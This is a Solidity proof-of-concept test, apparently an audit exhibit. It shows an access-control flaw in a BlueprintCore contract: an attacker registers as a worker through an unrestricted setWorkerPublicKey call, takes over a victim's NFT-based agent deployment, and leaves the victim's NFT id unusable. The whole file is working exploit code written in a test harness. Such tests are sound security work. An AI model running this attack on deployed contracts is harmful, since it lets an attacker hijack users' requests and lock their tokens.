// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../src/BlueprintCore.sol";

contract Exploit_467_L08_r1 is ExhibitHarness {
    address victim = address(0xBEEF);
    address attacker = address(0xCAFE);
    MockERC721 nft;
    bytes32 requestID;

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        _setupNFT();
        _attackerRegisters();
        _victimCreatesAgent();
        _assertHarm();
    }

    function _setupNFT() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
    }

    function _attackerRegisters() private {
        bytes memory data = abi.encodeWithSignature("setWorkerPublicKey(bytes)", "fakekey");
        bool ok = _bypass("anyoneSetsWorkerPublicKey", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        address[] memory workers = blueprint.getWorkerAddresses();
        bool found = false;
        for (uint i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) found = true;
        }
        assertTrue(found, "attacker not in worker list");
    }

    function _victimCreatesAgent() private {
        bytes32 pid = keccak256("nft-project");
        string memory proposal = "base64proposal";
        string memory serverURL = "https://example.com";
        vm.prank(victim);
        requestID = blueprint.createAgentWithNFT(pid, proposal, attacker, serverURL, 1);
    }

    function _assertHarm() private {
        (BlueprintCore.Status status, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint(status), uint(BlueprintCore.Status.Pickup), "status not Pickup");
        assertEq(worker, attacker, "worker not attacker");
        assertEq(uint(blueprint.nftTokenIdMap(1)), uint(BlueprintCore.Status.Pickup), "NFT not marked Pickup");

        vm.prank(victim);
        vm.expectRevert("NFT token id already used");
        blueprint.createAgentWithNFT(keccak256("nft-project-2"), "base64proposal", attacker, "https://example.com", 1);
    }
}
